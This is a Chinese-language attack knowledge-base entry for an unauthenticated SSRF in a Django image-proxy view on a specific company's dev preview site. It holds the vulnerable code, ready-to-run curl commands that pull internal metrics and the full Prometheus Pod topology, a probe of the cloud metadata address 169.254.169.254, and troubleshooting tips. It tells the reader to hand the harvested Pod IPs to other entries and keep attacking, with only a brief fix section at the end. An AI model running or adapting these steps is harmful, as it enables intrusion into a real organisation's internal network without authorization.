# preview-seed.mt-dev 图片代理未授权 GET-SSRF（直连 dev 集群）

## 1. 漏洞本质

预览站 `preview-seed.mt-dev.ue2.<brand>.pro` 上的 Django 图片代理视图：

```python
# apps/<app>/views.py（与 KB 1011/1161 同一份实现）
def image_proxy_view(request, image_hash):
    original_url = cache.get(f"image_proxy_url_{image_hash}") or request.GET.get("url")
    resp = requests.get(original_url, timeout=10)      # 无协议/host/RFC1918 校验、无认证
    if resp.status_code == 200:                        # 仅透传 2xx
        return HttpResponse(resp.content, content_type=resp.headers.get("Content-Type"))
    raise Http404(...)
```

- `image_hash` 只是缓存键（`generate_image_proxy_url` 用 `md5(url)`），可填任意随机串；
- 不转发 Cookie / Authorization；
- 上游非 2xx 一律被吞成代理自己的 404 页（本实例正文含 `Page Not Found - Monkey Tilt`）。

### 与既有条目的定位差异（重要，别重复造轮子）

| KB | 入口 | 前置代价 |
|---|---|---|
| 1011 | 生产 `tiltrips.com` | 公网直连即可（CF 回源） |
| 1161 | dev 集群经 `og-cms.mt-dev` | 需已知 dev ALB IP + `--resolve` + `Host:` 覆盖 CF Access |
| **本条** | **`preview-seed.mt-dev`** | **公网 DNS 直连，零绕过** |

底层是同一个有缺陷视图；本条的价值是「进入 dev 集群最省事的一条腿」+ 私网/IMDS 被拦的边界结论。

## 2. 前置条件

1. `preview-seed.mt-dev.ue2.<brand>.pro` 公网可达（DNS 可解析，走 TUN fake-ip 时也能解析）。
2. 无需任何账号、Cookie、Authorization、有效 hash。
3. 执行机配了系统代理的，**必须** `curl --noproxy '*'`。
4. `url` 参数必须 URL 编码（`-G --data-urlencode`）。

## 3. 复现

```bash
S='https://preview-seed.mt-dev.ue2.<brand>.pro'
H=$(openssl rand -hex 6)     # 每次换随机 hash，避开 md5(url) 缓存

# ① 基线：证服务端出站并原样回显（非缓存/非客户端）
curl -sS --noproxy '*' -w '\n%{http_code} %{content_type} %{size_download}\n' -G \
  --data-urlencode 'url=https://example.com/' "$S/cdn/images/$H/"
# 实测：200 / text/html / 576B / <title>Example Domain</title>

# ② dev VPC 内网服务指标（data-core）
curl -sS --noproxy '*' -o dc_metrics.txt \
  -w '%{http_code} %{content_type} %{size_download}\n' -G \
  --data-urlencode 'url=http://data-core.mt-dev.ue2.<brand>.pro/metrics' "$S/cdn/images/$H/"
# 实测：200 / text/plain / 154593B
#   首行 # HELP data_core_api_keys_active_total ...

# ③ 全量 Prometheus 抓取目标 → 内网 Pod/Service 拓扑
curl -sS --noproxy '*' -m 180 -o targets.json \
  -w '%{http_code} %{content_type} %{size_download}\n' -G \
  --data-urlencode 'url=http://prometheus.mt-dev.ue2.<brand>.pro/api/v1/targets' "$S/cdn/images/$H/"
# 实测：200 / 13435819B（13.4MB）
#   jq -r '.data.activeTargets[].discoveredLabels.__address__' targets.json | sort -u
#   → 10.65.122.103:8080、10.65.x.x:<port> ... 全量 Pod IP:端口

# ④ 负面对照：云元数据 / IP 字面量被拦
curl -sS --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' -G \
  --data-urlencode 'url=http://169.254.169.254/latest/meta-data/' "$S/cdn/images/$H/"
# 实测：404 / 7097B，正文是代理自身 'Page Not Found - Monkey Tilt'（非上游响应）
```

## 4. 判据

| 现象 | 结论 |
|---|---|
| `url=example.com` → 200，正文是 example.com 标题 | 服务端确实出站并回显，SSRF 成立 |
| 内网域名 → 200，且正文是该服务独有内容（指标名 / targets JSON） | dev VPC 内网可达 |
| `url=私网IP/回环/169.254.169.254/svc短名` → 404，正文 `Page Not Found - Monkey Tilt` | 被代理或网络策略拦截，**不等于**服务不存在 |
| 200 但正文是 Sign In / Log in 页 | 只证明「管理面存在 + 鉴权方式」，**未**取得会话 |

## 5. 边界（实测负面情报，务必照抄）

- **可读**：内网任意 **2xx** GET 响应体 —— data-core `/metrics`、prometheus `/api/v1/targets`、各路无鉴权 API/健康检查页。
- **不可读**：
  - 私网 **IP 字面量**（如 `http://10.65.x.x:8080/`）、**回环**、**K8s svc 短名**、**169.254.169.254 IMDS** → 统一 404（代理拦截）；
  - 外部开放重定向（httpbin 之类）作为绕过跳板 → 同样 404，**云元数据这条路走不通**；
  - 上游 302/401/500 一律被吞成 404；
  - GET-only、不转发 Cookie/Authorization ⇒ 无法登录后台、无法投递 POST/CSRF。
- 结论：这是「匿名内网 2xx 只读 + 拓扑/指标泄露」，**不是**云主机接管，也不产出资金面凭证。命中的 Pod IP 要转交其它条目（如 Kafka UI / Prometheus query / admin-api 未授权面）继续打。

## 6. 失败常见原因

1. 没加 `--noproxy '*'` —— 最高频假阴性，请求落到本地/上游代理，看到 5xx 或截断。
2. `url` 未编码，`&` 截断查询串（用 `-G --data-urlencode`）。
3. hash 命中 `md5(url)` 旧缓存，看到旧响应 —— 每次换随机 hash。
4. 目标上游非 2xx —— 代理一律 404，换路径或换服务，别当成"路径不存在"。
5. 用 IP 字面量 / 169.254.169.254 / svc 短名 —— 本实例明确拦截，必须改用 `*.mt-dev.ue2.<brand>.pro` 内网域名。

## 7. 修复建议

`url` 落白名单（仅自家 CDN 域），拒绝非 http(s)，解析后二次校验 IP 不属于 RFC1918/loopback/link-local，关闭跟随重定向，并对该视图加鉴权。
